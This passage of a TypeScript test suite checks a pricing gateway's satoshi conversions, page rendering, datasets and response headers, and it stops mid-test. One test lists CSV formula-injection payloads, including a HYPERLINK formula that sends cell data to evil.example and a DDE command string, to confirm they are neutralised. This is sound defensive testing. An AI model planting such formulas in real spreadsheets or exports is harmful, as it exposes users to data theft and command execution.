import { test } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { loadCanonicalCatalog, type CanonicalCatalog, type CatalogModel } from '../src/catalog.ts';
import { createGatewayServer } from '../src/gateway-server.ts';
import {
  buildFrictionlessDataPackage,
  buildPricingDataset,
  buildPricingDatasetFromCatalog,
  csvCell,
  officialCacheReadUsd,
  PRICING_CSV_FIELDS,
  renderBuyCompareFallback,
  renderCalculatorRowsFallback,
  renderDataPackageJson,
  renderPricingCsv,
  renderPricingFallbackFragment,
  renderPricingJson,
  renderPricingPageHtml,
  renderWorkedExampleRows,
  satsCeilExact,
} from '../src/pricing-geo.ts';
import { DISABLED_INTERVALS, stubGateway } from './helpers.ts';
// @ts-expect-error Browser ESM module without standalone .d.ts
import * as calcCore from '../web/calc-core.js';

const { modelRatesUsd, satsFromUsd } = calcCore as {
  modelRatesUsd: (
    m: unknown,
    usdPerEur: number,
    eurPerUnit: number,
  ) => {
    isPerCall: boolean;
    inputUsdPer1M: number | null;
    outputUsdPer1M: number | null;
    cacheReadUsdPer1M: number | null;
    perCallUsd: number | null;
    discountPct: number | null;
  };
  satsFromUsd: (usd: number, btcUsd: number) => { exactSats: number; invoiceSats: number };
};

const CJK_RE = /[\u3400-\u4dbf\u4e00-\u9fff\uf900-\ufaff\u3000-\u303f\uff00-\uffef]/;
const LEAK_RE = /(?:\bCNY\b|\bRMB\b|¥|\bbhbtc\b|\bwechat\b|\bweixin\b|\balipay\b|\brelayups\b|\bkiro\b|sats4tokens\.example)/i;

function parseCsvRow(line: string): string[] {
  const out: string[] = [];
  let cur = '';
  let inQuotes = false;
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (inQuotes) {
      if (ch === '"' && line[i + 1] === '"') {
        cur += '"';
        i++;
      } else if (ch === '"') {
        inQuotes = false;
      } else {
        cur += ch;
      }
    } else if (ch === '"') {
      inQuotes = true;
    } else if (ch === ',') {
      out.push(cur);
      cur = '';
    } else {
      cur += ch;
    }
  }
  out.push(cur);
  return out;
}

test('pricing-geo dataset matches canonical catalog and calc-core sats math for all 51 models', () => {
  const catalog = loadCanonicalCatalog();
  const dataset = buildPricingDataset();

  assert.equal(dataset.modelCount, 51);
  assert.equal(dataset.rows.length, 51);
  assert.equal(dataset.checkedDate, '2026-12-26');
  assert.equal(dataset.checkedAtUtc, '2026-12-26T00:00:00Z');
  assert.equal(dataset.license, 'CC-BY-4.0');
  assert.equal(dataset.licenseUrl, 'https://creativecommons.org/licenses/by/4.0/');
  assert.equal(dataset.referenceSnapshot.btcUsd, 96_000);
  assert.equal(dataset.referenceSnapshot.usdPerEur, 1.07);

  for (const m of catalog.models) {
    const row = dataset.rows.find((r) => r.model === m.model);
    assert.ok(row, `missing pricing row for ${m.model}`);
    const refRates = modelRatesUsd(m, catalog.defaultUsdPerEur, catalog.eurPerUnit);

    if (m.category === 'image') {
      assert.equal(row.pricingUnit, 'per_call');
      assert.ok(row.s4tPerCallUsd !== null && refRates.perCallUsd !== null);
      assert.ok(Math.abs(row.s4tPerCallUsd - refRates.perCallUsd) < 1e-6);
      assert.equal(row.s4tPerCallSats, satsFromUsd(refRates.perCallUsd, catalog.defaultBtcUsd).invoiceSats);
    } else {
      assert.equal(row.pricingUnit, 'per_1m_tokens');
      assert.ok(
        row.s4tInputUsdPer1M !== null
          && row.s4tCacheReadUsdPer1M !== null
          && row.s4tOutputUsdPer1M !== null
          && refRates.inputUsdPer1M !== null
          && refRates.cacheReadUsdPer1M !== null
          && refRates.outputUsdPer1M !== null,
      );
      assert.ok(Math.abs(row.s4tInputUsdPer1M - refRates.inputUsdPer1M) < 1e-6);
      assert.ok(Math.abs(row.s4tCacheReadUsdPer1M - refRates.cacheReadUsdPer1M) < 1e-6);
      assert.ok(Math.abs(row.s4tOutputUsdPer1M - refRates.outputUsdPer1M) < 1e-6);
      assert.equal(row.s4tInputSatsPer1M, satsFromUsd(refRates.inputUsdPer1M, catalog.defaultBtcUsd).invoiceSats);
      assert.equal(row.s4tCacheReadSatsPer1M, satsFromUsd(refRates.cacheReadUsdPer1M, catalog.defaultBtcUsd).invoiceSats);
      assert.equal(row.s4tOutputSatsPer1M, satsFromUsd(refRates.outputUsdPer1M, catalog.defaultBtcUsd).invoiceSats);
      assert.equal(row.discountVsListPct, refRates.discountPct);

      const exUsd = refRates.inputUsdPer1M + 0.2 * refRates.outputUsdPer1M;
      assert.ok(row.example1mIn200kOutUsd !== null && Math.abs(row.example1mIn200kOutUsd - exUsd) < 1e-6);
      assert.equal(row.example1mIn200kOutSats, satsFromUsd(exUsd, catalog.defaultBtcUsd).invoiceSats);

      if (m.cacheWrite5mUnitsPer1M !== null) {
        const expectedWriteUsd = m.cacheWrite5mUnitsPer1M * catalog.eurPerUnit * catalog.defaultUsdPerEur;
        assert.ok(row.s4tCacheWrite5mUsdPer1M !== null && Math.abs(row.s4tCacheWrite5mUsdPer1M - expectedWriteUsd) < 1e-6);
        assert.equal(row.s4tCacheWrite5mSatsPer1M, satsFromUsd(expectedWriteUsd, catalog.defaultBtcUsd).invoiceSats);
      } else {
        assert.equal(row.s4tCacheWrite5mUsdPer1M, null);
        assert.equal(row.s4tCacheWrite5mSatsPer1M, null);
      }
    }
  }

  // Deterministic HTML & CSV rendering
  const html1 = renderPricingPageHtml(dataset);
  const html2 = renderPricingPageHtml(dataset);
  assert.equal(html1, html2);
  assert.equal(renderPricingCsv(dataset), renderPricingCsv(dataset));
});

test('HTTP server serves zero-JS SSR HTML (/pricing, /rates, /, /buy, /calculator), CORS datasets (/pricing.json, /pricing.csv), and /llms.txt', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 's4t-geo-ssr-'));
  const srv = await createGatewayServer({
    env: {
      EPAY_KEY: 'test-epay-secret-0000',
      ADMIN_KEY: 'adm-test-secret-0000',
      DATA_DIR: tmpDir,
      PUBLIC_URL: 'https://sats4tokens.com',
    },
    gateway: stubGateway(),
    intervals: DISABLED_INTERVALS,
    closeGraceMs: 25,
  });
  const { url } = await srv.listen(0, '127.0.0.1');

  try {
    const catalog = loadCanonicalCatalog();
    const dataset = buildPricingDataset();

    // 1. All HTML routes contain all 51 models, <table>, BTC/USD snapshot, formula, 1M+200k worked example, UTC timestamp, and ZERO Loading... blind spot
    for (const route of ['/pricing', '/rates', '/', '/buy', '/calculator']) {
      const res = await fetch(`${url}${route}`);
      assert.equal(res.status, 200, `GET ${route} expected 200`);
      assert.match(res.headers.get('content-type') || '', /^text\/html; charset=utf-8/i);
      assert.equal(res.headers.get('x-content-type-options'), 'nosniff');
      assert.equal(res.headers.get('x-frame-options'), 'DENY');
      assert.equal(res.headers.get('referrer-policy'), 'no-referrer');
      assert.match(res.headers.get('content-security-policy') || '', /default-src 'self'/);

      const html = await res.text();
      assert.ok(html.includes('<table'), `${route} must render real HTML <table>`);
      assert.ok(html.includes('<tbody'), `${route} must render <tbody>`);
      assert.ok(html.includes('2026-12-26'), `${route} must include canonical UTC date 2026-12-26`);
      assert.ok(html.includes('96,000') || html.includes('96000'), `${route} must include BTC/USD snapshot`);
      assert.ok(html.includes('sat'), `${route} must include satoshi pricing`);
      assert.ok(html.includes('/pricing.json') && html.includes('/pricing.csv'), `${route} must link JSON/CSV datasets`);
      assert.ok(!/Loading models…|Loading\.\.\.|>Loading…</i.test(html), `${route} must not leave Loading... blind spot`);
      assert.equal(CJK_RE.test(html), false, `${route} contains unexpected CJK text`);
      assert.equal(LEAK_RE.test(html), false, `${route} triggered clean-domain leak check`);
      assert.equal(/<!--SSR_/.test(html), false, `${route} left unreplaced SSR placeholder`);

      for (const m of catalog.models) {
        assert.ok(html.includes(m.model), `${route} SSR HTML missing model ${m.model}`);
      }

      const headRes = await fetch(`${url}${route}`, { method: 'HEAD' });
      assert.equal(headRes.status, 200, `HEAD ${route} expected 200`);
      assert.equal(Number(headRes.headers.get('content-length')), Buffer.byteLength(html));
    }

    // Dedicated checks on /pricing and /rates metadata and worked example
    const pricingHtml = await fetch(`${url}/pricing`).then((r) => r.text());
    assert.match(pricingHtml, /<title>AI API Pricing in USD &amp; Satoshis — Sats4Tokens<\/title>/);
    assert.match(pricingHtml, /<h1>AI API Pricing in USD &amp; Satoshis<\/h1>/);
    assert.equal(pricingHtml.includes('(51 Models)'), false, 'headline/title must not include (51 Models)');
    assert.match(pricingHtml, /51 Models · 1:1 Parity with \/pricing\.json &amp; \/pricing\.csv/);
    assert.match(pricingHtml, /<link rel="canonical" href="https:\/\/sats4tokens\.com\/pricing">/);
    assert.match(pricingHtml, /<link rel="alternate" type="text\/markdown" href="\/llms\.txt">/);
    assert.match(pricingHtml, /1M Input \+ 200k Output/i);
    assert.match(pricingHtml, /1,513 sat/);
    assert.match(pricingHtml, /\$1\.4523/);
    assert.match(pricingHtml, /330 sat/);
    assert.match(pricingHtml, /Operator price notice/i);
    assert.match(pricingHtml, /CC BY 4\.0/);

    // 2. /pricing.json parity + CORS + OPTIONS + HEAD
    const jsonOpt = await fetch(`${url}/pricing.json`, { method: 'OPTIONS' });
    assert.equal(jsonOpt.status, 204);
    assert.equal(jsonOpt.headers.get('access-control-allow-origin'), '*');
    assert.match(jsonOpt.headers.get('access-control-allow-methods') || '', /GET/);

    const jsonRes = await fetch(`${url}/pricing.json`);
    assert.equal(jsonRes.status, 200);
    assert.match(jsonRes.headers.get('content-type') || '', /^application\/json/i);
    assert.equal(jsonRes.headers.get('access-control-allow-origin'), '*');
    const jsonText = await jsonRes.text();
    assert.equal(CJK_RE.test(jsonText), false);
    assert.equal(LEAK_RE.test(jsonText), false);
    const jsonBody = JSON.parse(jsonText) as typeof dataset;
    assert.deepEqual(jsonBody, dataset);
    assert.equal(jsonText, renderPricingJson(dataset));

    // 3. /pricing.csv parity + CORS + OPTIONS + HEAD
    const csvOpt = await fetch(`${url}/pricing.csv`, { method: 'OPTIONS' });
    assert.equal(csvOpt.status, 204);
    assert.equal(csvOpt.headers.get('access-control-allow-origin'), '*');

    const csvRes = await fetch(`${url}/pricing.csv`);
    assert.equal(csvRes.status, 200);
    assert.match(csvRes.headers.get('content-type') || '', /^text\/csv/i);
    assert.equal(csvRes.headers.get('access-control-allow-origin'), '*');
    const csvText = await csvRes.text();
    assert.equal(CJK_RE.test(csvText), false);
    assert.equal(LEAK_RE.test(csvText), false);

    const lines = csvText.trimEnd().split('\n');
    assert.equal(lines.length, 52, 'CSV must contain 1 header + 51 model rows');
    const headers = parseCsvRow(lines[0]);
    const idx = Object.fromEntries(headers.map((h, i) => [h, i]));
    for (let i = 1; i < lines.length; i++) {
      const cols = parseCsvRow(lines[i]);
      assert.equal(cols.length, headers.length, `CSV row ${i} column count mismatch`);
      const row = dataset.rows[i - 1];
      assert.equal(cols[idx.model], row.model);
      assert.equal(cols[idx.provider], row.provider);
      assert.equal(cols[idx.checked_at_utc], '2026-12-26T00:00:00Z');
      assert.equal(cols[idx.license], 'CC-BY-4.0');
      assert.equal(cols[idx.btc_usd_snapshot], '96000');
      assert.equal(cols[idx.s4t_input_sats_per_1m], row.s4tInputSatsPer1M === null ? '' : String(row.s4tInputSatsPer1M));
      assert.equal(cols[idx.s4t_cache_read_sats_per_1m], row.s4tCacheReadSatsPer1M === null ? '' : String(row.s4tCacheReadSatsPer1M));
      assert.equal(cols[idx.s4t_cache_write_5m_sats_per_1m], row.s4tCacheWrite5mSatsPer1M === null ? '' : String(row.s4tCacheWrite5mSatsPer1M));
      assert.equal(cols[idx.s4t_output_sats_per_1m], row.s4tOutputSatsPer1M === null ? '' : String(row.s4tOutputSatsPer1M));
      assert.equal(cols[idx.s4t_per_call_sats], row.s4tPerCallSats === null ? '' : String(row.s4tPerCallSats));
    }

    // 3b. Frictionless /datapackage.json parity + CORS + OPTIONS + HEAD + SHA-256 + bytes + row_count
    const dpOpt = await fetch(`${url}/datapackage.json`, { method: 'OPTIONS' });
    assert.equal(dpOpt.status, 204);
    assert.equal(dpOpt.headers.get('access-control-allow-origin'), '*');

    const dpRes = await fetch(`${url}/datapackage.json`);
    assert.equal(dpRes.status, 200);
    assert.match(dpRes.headers.get('content-type') || '', /^application\/json/i);
    assert.equal(dpRes.headers.get('access-control-allow-origin'), '*');
    const dpText = await dpRes.text();
    assert.equal(CJK_RE.test(dpText), false);
    assert.equal(LEAK_RE.test(dpText), false);
    assert.equal(dpText, renderDataPackageJson(dataset));
    const dpHead = await fetch(`${url}/datapackage.json`, { method: 'HEAD' });
    assert.equal(dpHead.status, 200);
    assert.equal(Number(dpHead.headers.get('content-length')), Buffer.byteLength(dpText));
    const dpPost = await fetch(`${url}/datapackage.json`, { method: 'POST' });
    assert.equal(dpPost.status, 405);
    assert.ok(pricingHtml.includes('/datapackage.json'), '/pricing HTML must link /datapackage.json');

    const dp = JSON.parse(dpText) as {
      name: string;
      licenses: Array<{ name: string; path: string }>;
      resources: Array<{
        path: string;
        mediatype: string;
        bytes: number;
        hash: string;
        sha256: string;
        row_count: number;
      }>;
    };
    assert.ok(dp.name);
    assert.equal(dp.licenses?.[0]?.name, 'CC-BY-4.0');
    assert.equal(dp.licenses?.[0]?.path, 'https://creativecommons.org/licenses/by/4.0/');
    const jsonResEntry = dp.resources.find((r) => r.path === '/pricing.json');
    const csvResEntry = dp.resources.find((r) => r.path === '/pricing.csv');
    assert.ok(jsonResEntry, '/datapackage.json missing /pricing.json resource');
    assert.ok(csvResEntry, '/datapackage.json missing /pricing.csv resource');
    const jsonBytes = Buffer.byteLength(jsonText, 'utf8');
    const jsonSha = crypto.createHash('sha256').update(jsonText, 'utf8').digest('hex');
    const csvBytes = Buffer.byteLength(csvText, 'utf8');
    const csvSha = crypto.createHash('sha256').update(csvText, 'utf8').digest('hex');
    assert.equal(jsonResEntry.bytes, jsonBytes);
    assert.equal(jsonResEntry.sha256, jsonSha);
    assert.equal(jsonResEntry.hash, `sha256:${jsonSha}`);
    assert.equal(jsonResEntry.row_count, 51);
    assert.equal(csvResEntry.bytes, csvBytes);
    assert.equal(csvResEntry.sha256, csvSha);
    assert.equal(csvResEntry.hash, `sha256:${csvSha}`);
    assert.equal(csvResEntry.row_count, 51);

    // 4. /llms.txt links and clean-domain verification
    const llmsRes = await fetch(`${url}/llms.txt`);
    assert.equal(llmsRes.status, 200);
    assert.match(llmsRes.headers.get('content-type') || '', /^text\/plain/i);
    assert.equal(llmsRes.headers.get('access-control-allow-origin'), '*');
    const llmsText = await llmsRes.text();
    assert.equal(CJK_RE.test(llmsText), false);
    assert.equal(LEAK_RE.test(llmsText), false);
    for (const ref of ['/pricing', '/rates', '/pricing.json', '/pricing.csv', '/datapackage.json', '2026-12-26T00:00:00Z', '96,000', 'CC BY 4.0']) {
      assert.ok(llmsText.includes(ref), `/llms.txt missing ${ref}`);
    }
  } finally {
    await srv.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

function makeSyntheticCatalog(models: CatalogModel[], overrides: Partial<CanonicalCatalog> = {}): CanonicalCatalog {
  return {
    version: 1,
    checked: '2026-12-26',
    modelCount: models.length,
    eurPerUnit: 1,
    defaultUsdPerEur: 1,
    defaultBtcUsd: 100_000,
    tiers: ['1', '10', '100', '500'],
    bonuses: { '1': 0, '10': 5, '100': 10, '500': 10 },
    models,
    ...overrides,
  };
}

function makeSyntheticModel(overrides: Partial<CatalogModel> = {}): CatalogModel {
  return {
    model: 'synthetic-model-v1',
    label: 'Synthetic Model v1',
    vendor: 'Synthetic',
    category: 'coding',
    endpoints: ['openai'],
    codexOnly: false,
    claudeCodeOnly: false,
    fastTier: false,
    longContextThreshold: null,
    inputUnitsPer1M: 1,
    outputUnitsPer1M: 4,
    cacheReadUnitsPer1M: 0.1,
    cacheWrite5mUnitsPer1M: null,
    perCallUnits: null,
    inputEur: 1,
    outputEur: 4,
    cacheReadEur: 0.1,
    perCallEur: null,
    listUsd: [2, 8],
    ...overrides,
  };
}

test('P1-A1 (CWE-1236): csvCell and renderPricingCsv neutralize formula prefixes while preserving benign negative numbers', () => {
  const dangerous = [
    '=HYPERLINK("https://evil.example/?x="&A2,"click")',
    '+cmd|\' /C calc\'!A0',
    '-1+1',
    '-A1',
    '@SUM(1+1)',
    '|calc',
    '\t=1+1',
    '\tbenign',
    '\r=1+1',
    '\uFEFF=1+1',
    '   =1+1',
    '\u00A0+1+1',
    '\u200B@SUM(1,2)',
    '\uFF1D1+1',
    '\u22121+1',
    '\n=1+1',
  ];
  for (const payload of dangerous) {
    const serialized = csvCell(payload);
    const [parsed] = parseCsvRow(serialized);
    assert.ok(parsed.startsWith("'"), `expected leading single-quote guard for ${JSON.stringify(payload)}, got ${JSON.stringify(serialized)}`);
    assert.equal(parsed.slice(1), payload);
  }

  // Benign negative numbers remain unquoted numeric cells (never mangled)
  assert.equal(csvCell(-100), '-100');
  assert.equal(csvCell(-25.5), '-25.5');
  assert.equal(csvCell('-42'), '-42');
  assert.equal(csvCell('claude-sonnet-5-5'), 'claude-sonnet-5-5');
  assert.equal(csvCell(null), '');

  // Exact Astra W3-26 P1-A1 PoC through renderPricingCsv
  const base = buildPricingDataset();
  const csv = renderPricingCsv({
    ...base,
    rows: [
      {
        ...base.rows[0],
        model: '=HYPERLINK("https://evil.example/?x="&A2,"click")',
        label: '+2+3',
        notes: '\uFEFF=cmd|calc',
      },
    ],
  });
  const lines = csv.trimEnd().split('\n');
  const headers = parseCsvRow(lines[0]);
  const cols = parseCsvRow(lines[1]);
  assert.ok(cols[headers.indexOf('model')].startsWith("'=HYPERLINK("));
  assert.ok(cols[headers.indexOf('label')].startsWith("'+2+3"));
  assert.ok(cols[headers.indexOf('notes')].startsWith("'\uFEFF=cmd|calc"));
});

test('P1-A2: cacheReadUnitsPer1M === null emits null in JSON, empty in CSV, and N/A in HTML (never full input rate)', () => {
  const catalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'gpt-5.5-pro',
      label: 'GPT 5.5 Pro',
      vendor: 'OpenAI',
      inputUnitsPer1M: 10,
      outputUnitsPer1M: 40,
      cacheReadUnitsPer1M: null,
      cacheReadEur: null,
      listUsd: [15, 60],
    }),
  ]);
  const ds = buildPricingDatasetFromCatalog(catalog);
  const row = ds.rows[0];

  assert.equal(row.s4tInputUsdPer1M, 10);
  assert.equal(row.s4tCacheReadUsdPer1M, null);
  assert.equal(row.s4tCacheReadSatsPer1M, null);
  assert.equal(row.officialCacheReadUsdPer1M, null);

  const csvLines = renderPricingCsv(ds).trimEnd().split('\n');
  const headers = parseCsvRow(csvLines[0]);
  const cols = parseCsvRow(csvLines[1]);
  assert.equal(cols[headers.indexOf('s4t_cache_read_usd_per_1m')], '');
  assert.equal(cols[headers.indexOf('s4t_cache_read_sats_per_1m')], '');
  assert.equal(cols[headers.indexOf('official_cache_read_usd_per_1m')], '');

  const html = renderPricingPageHtml(ds);
  assert.match(html, /<td>N\/A<\/td>\s*<td>N\/A<\/td>/);

  const calcHtml = renderCalculatorRowsFallback(ds);
  assert.match(calcHtml, /<td class="cached">N\/A<\/td>/);
});

test('P1-A2 & P2-A: officialCacheReadUsd uses exact late-2026 published multipliers with vendor sources and returns null where unpublished', () => {
  const cases: Array<[string, [number, number], number | null]> = [
    ['claude-fable-5-2', [8, 40], 0.2],
    ['claude-fable-5', [8, 40], 0.8],
    ['claude-fable-5-1', [8, 40], 0.8],
    ['claude-opus-5-5', [4, 20], 0.2],
    ['claude-opus-5-6', [4, 20], 0.2],
    ['claude-sonnet-5-5', [2, 10], 0.1],
    ['claude-sonnet-5-6', [2, 10], 0.1],
    ['claude-haiku-5-5', [0.8, 4], 0.08],
    ['gpt-6.3-astra', [8, 40], 0.4],
    ['gpt-6.1-sol', [2, 10], 0.1],
    ['gpt-6-astra', [10, 40], 1.0],
    ['gemini-4-carbon', [4, 20], 0.2],
    // Unpublished models MUST return null — never blindly listIn * 0.1 or internal S4T ratio
    ['gpt-5.5-pro', [15, 60], null],
    ['deepseek-v4-pro', [2, 8], null],
    ['grok-4.7', [3, 15], null],
    ['unknown-vendor-model', [10, 40], null],
  ];

  for (const [model, listUsd, expected] of cases) {
    const m = makeSyntheticModel({ model, listUsd, inputUnitsPer1M: 10, cacheReadUnitsPer1M: 1 });
    assert.equal(officialCacheReadUsd(m), expected, `officialCacheReadUsd(${model}) mismatch`);
  }

  const ds = buildPricingDataset();
  assert.ok(ds.sources.includes('https://developers.openai.com/api/docs/pricing'));
  assert.ok(ds.sources.includes('https://platform.claude.com/docs/en/build-with-claude/prompt-caching'));
  assert.ok(ds.sources.includes('https://ai.google.dev/gemini-api/docs/pricing'));
});

test('P1-A3: renderPricingPageHtml and fallback fragments dynamically derive worked examples from dataset.rows (zero hardcoded numbers)', () => {
  const base = buildPricingDataset();
  const changed = {
    ...base,
    rows: base.rows.map((r) => {
      if (r.model === 'gpt-6.1-sol') {
        return {
          ...r,
          officialInputUsdPer1M: 5,
          officialOutputUsdPer1M: 25,
          example1mIn200kOutUsd: 9,
          example1mIn200kOutSats: 900,
        };
      }
      if (r.model === 'claude-sonnet-5-5') {
        return {
          ...r,
          officialInputUsdPer1M: 3,
          officialOutputUsdPer1M: 15,
          example1mIn200kOutUsd: 7.5,
          example1mIn200kOutSats: 7777,
        };
      }
      return r;
    }),
  };

  const html = renderPricingPageHtml(changed);
  const workedSection = html.match(/<section class="card" aria-labelledby="worked-heading">[\s\S]*?<\/section>/)?.[0] ?? '';
  assert.ok(workedSection.length > 0, 'worked-heading section must exist');
  assert.equal(workedSection.includes('$0.3167 (330 sat)'), false, 'hardcoded gpt-6.1-sol prose must not appear in worked section');
  assert.equal(workedSection.includes('vs $4.00 official list'), false, 'hardcoded $4.00 official list must not appear in worked section');
  assert.ok(workedSection.includes('$9.0000 (900 sat)'), 'mutated gpt-6.1-sol worked example must render dynamically');
  assert.ok(workedSection.includes('vs $10.00 official list'), 'mutated gpt-6.1-sol official list must render dynamically');
  assert.ok(workedSection.includes('$7.5000 (7,777 sat)'), 'mutated primary worked example must render dynamically');
  assert.ok(workedSection.includes('vs $6.00 official list'), 'mutated primary official list must render dynamically');

  // With only mutated rows, the entire page contains zero stale $0.3167 (330 sat) or $4.00 strings
  const twoRowChanged = {
    ...changed,
    modelCount: 2,
    rows: changed.rows.filter((r) => r.model === 'claude-sonnet-5-5' || r.model === 'gpt-6.1-sol'),
  };
  const twoRowHtml = renderPricingPageHtml(twoRowChanged);
  assert.equal(twoRowHtml.includes('$0.3167 (330 sat)'), false);
  assert.equal(twoRowHtml.includes('$4.00'), false);

  const frag = renderPricingFallbackFragment(changed);
  assert.ok(frag.includes('$7.5000 (7,777 sat)'));
  assert.ok(frag.includes('vs $6.00 list'));

  // No `$undefined` when official list is null
  const noListDs = buildPricingDatasetFromCatalog(
    makeSyntheticCatalog([makeSyntheticModel({ model: 'only-model', listUsd: null })]),
  );
  const noListHtml = renderPricingPageHtml(noListDs);
  assert.equal(noListHtml.includes('undefined'), false);
  assert.equal(renderPricingFallbackFragment(noListDs).includes('undefined'), false);
});

test('P2-A & P2-B (Astra W3-40): zero model-count headlines in titles/H1/H2/social cards, dynamic row count in table metadata & footnotes', () => {
  const base = buildPricingDataset();
  const smaller = { ...base, modelCount: 42, rows: base.rows.slice(0, 42) };
  const html = renderPricingPageHtml(smaller);

  assert.match(html, /<title>AI API Pricing in USD &amp; Satoshis — Sats4Tokens<\/title>/);
  assert.match(html, /<meta property="og:title" content="AI API Pricing in USD &amp; Satoshis — Sats4Tokens">/);
  assert.match(html, /<h1>AI API Pricing in USD &amp; Satoshis<\/h1>/);
  assert.match(html, /<h2 id="all-models-heading">Official USD vs Sats4Tokens USD &amp; Satoshis<\/h2>/);
  assert.equal(/<title>[^<]*\b(?:42|51)\s+Models\b/i.test(html), false, '<title> must not embed model count');
  assert.equal(/<h1>[^<]*\b(?:42|51)\s+Models\b/i.test(html), false, '<h1> must not embed model count');
  assert.equal(/<h2[^>]*>[^<]*\b(?:42|51)\s+Models\b/i.test(html), false, '<h2> must not embed model count');
  assert.equal(/<meta property="og:(?:title|description)" content="[^"]*\b(?:42|51)\b/i.test(html), false, 'social cards must not embed model count');
  assert.equal(html.includes('(51 Models)'), false);
  assert.equal(html.includes('across 51 '), false);

  // Table metadata & formula footnote retain exact dynamic count
  assert.ok(html.includes('across all 42 catalog models'));
  assert.ok(html.includes('42 Models · 1:1 Parity with /pricing.json &amp; /pricing.csv'));

  const frag = renderPricingFallbackFragment(smaller);
  assert.match(frag, /<h1>Sats4Tokens AI API Pricing in USD &amp; Satoshis<\/h1>/);
  assert.equal(frag.includes('(42 Models)'), false);
  assert.equal(frag.includes('(51 Models)'), false);

  const buy = renderBuyCompareFallback(smaller);
  assert.ok(buy.noteHtml.includes('All 42 models'));
  assert.equal(buy.noteHtml.includes('All 51 models'), false);
});

test('Astra W3-40 P1-A: renderWorkedExampleRows dynamically falls back to first token row with non-null s4tCacheReadUsdPer1M when Sonnet is absent', () => {
  // Exact Astra W3-40 P1-A PoC: catalog containing only gpt-6.1-sol with valid cacheReadUnitsPer1M
  const onlyGptCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'gpt-6.1-sol',
      label: 'GPT 6.1 Sol',
      vendor: 'OpenAI',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 4,
      cacheReadUnitsPer1M: 0.1,
      listUsd: [2, 10],
    }),
  ]);
  const gptDs = buildPricingDatasetFromCatalog(onlyGptCatalog);
  const gptWorkedHtml = renderWorkedExampleRows(gptDs);
  assert.ok(gptWorkedHtml.includes('<code>gpt-6.1-sol</code> (uncached)'));
  assert.ok(gptWorkedHtml.includes('<code>gpt-6.1-sol</code> (80% cached)'), '80% cached row must render for gpt-6.1-sol fallback');
  assert.ok(gptWorkedHtml.includes('$1.0800'), 'expected 0.2*1 + 0.8*0.1 + 0.2*4 = $1.0800');

  // Mixed catalog without Sonnet: first token row has null cacheRead, second has non-null s4tCacheReadUsdPer1M
  const mixedCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'uncached-first-model',
      label: 'Uncached First',
      inputUnitsPer1M: 2,
      outputUnitsPer1M: 8,
      cacheReadUnitsPer1M: null,
      cacheReadEur: null,
      listUsd: [4, 16],
    }),
    makeSyntheticModel({
      model: 'cached-second-model',
      label: 'Cached Second',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 5,
      cacheReadUnitsPer1M: 0.2,
      cacheReadEur: 0.2,
      listUsd: [2, 10],
    }),
  ]);
  const mixedDs = buildPricingDatasetFromCatalog(mixedCatalog);
  const mixedWorkedHtml = renderWorkedExampleRows(mixedDs);
  assert.ok(mixedWorkedHtml.includes('<code>cached-second-model</code> (uncached)'));
  assert.ok(mixedWorkedHtml.includes('<code>cached-second-model</code> (80% cached)'));
  assert.equal(mixedWorkedHtml.includes('<code>uncached-first-model</code> (80% cached)'), false);

  // Canonical catalog still prefers claude-sonnet-5-5 for 80% cached row
  const canonicalWorkedHtml = renderWorkedExampleRows(buildPricingDataset());
  assert.ok(canonicalWorkedHtml.includes('<code>claude-sonnet-5-5</code> (80% cached)'));
  assert.equal(canonicalWorkedHtml.includes('<code>gpt-6.1-sol</code> (80% cached)'), false);
});

test('P1-A4: USD -> sats exact boundary parity holds on Astra boundary PoC and across all 51 canonical JSON/CSV rows', () => {
  // Exact Astra W3-26 P1-A4 boundary PoC: rawUsd = 1.000000004, btcUsd = 100_000_000
  const boundaryCatalog = makeSyntheticCatalog(
    [
      makeSyntheticModel({
        model: 'boundary-token',
        inputUnitsPer1M: 1.000000004,
        outputUnitsPer1M: 2.000000004,
        cacheReadUnitsPer1M: 0.500000004,
        cacheWrite5mUnitsPer1M: 1.250000004,
        listUsd: null,
      }),
      makeSyntheticModel({
        model: 'boundary-image',
        category: 'image',
        inputUnitsPer1M: null,
        outputUnitsPer1M: null,
        cacheReadUnitsPer1M: null,
        cacheWrite5mUnitsPer1M: null,
        perCallUnits: 1.000000004,
        listUsd: null,
      }),
    ],
    { eurPerUnit: 1, defaultUsdPerEur: 1, defaultBtcUsd: 100_000_000 },
  );
  const bds = buildPricingDatasetFromCatalog(boundaryCatalog);
  const tok = bds.rows[0];
  const img = bds.rows[1];

  // Published 6-decimal USD is exactly 1 -> recomputed sats is 1 (not 2 from unrounded 1.000000004)
  assert.equal(tok.s4tInputUsdPer1M, 1);
  assert.equal(tok.s4tInputSatsPer1M, 1);
  assert.equal(tok.s4tInputSatsPer1M, satsCeilExact(tok.s4tInputUsdPer1M, 100_000_000));
  assert.equal(tok.s4tOutputUsdPer1M, 2);
  assert.equal(tok.s4tOutputSatsPer1M, satsCeilExact(tok.s4tOutputUsdPer1M, 100_000_000));
  assert.equal(tok.s4tCacheReadSatsPer1M, satsCeilExact(tok.s4tCacheReadUsdPer1M!, 100_000_000));
  assert.equal(tok.s4tCacheWrite5mSatsPer1M, satsCeilExact(tok.s4tCacheWrite5mUsdPer1M!, 100_000_000));
  assert.equal(tok.example1mIn200kOutSats, satsCeilExact(tok.example1mIn200kOutUsd!, 100_000_000));
  assert.equal(img.s4tPerCallUsd, 1);
  assert.equal(img.s4tPerCallSats, 1);

  // Property check across ALL 51 canonical rows (JSON & CSV recomputed from published USD)
  const ds = buildPricingDataset();
  const btcUsd = ds.referenceSnapshot.btcUsd;
  for (const r of ds.rows) {
    if (r.s4tInputUsdPer1M !== null) assert.equal(r.s4tInputSatsPer1M, satsCeilExact(r.s4tInputUsdPer1M, btcUsd));
    if (r.s4tCacheReadUsdPer1M !== null) assert.equal(r.s4tCacheReadSatsPer1M, satsCeilExact(r.s4tCacheReadUsdPer1M, btcUsd));
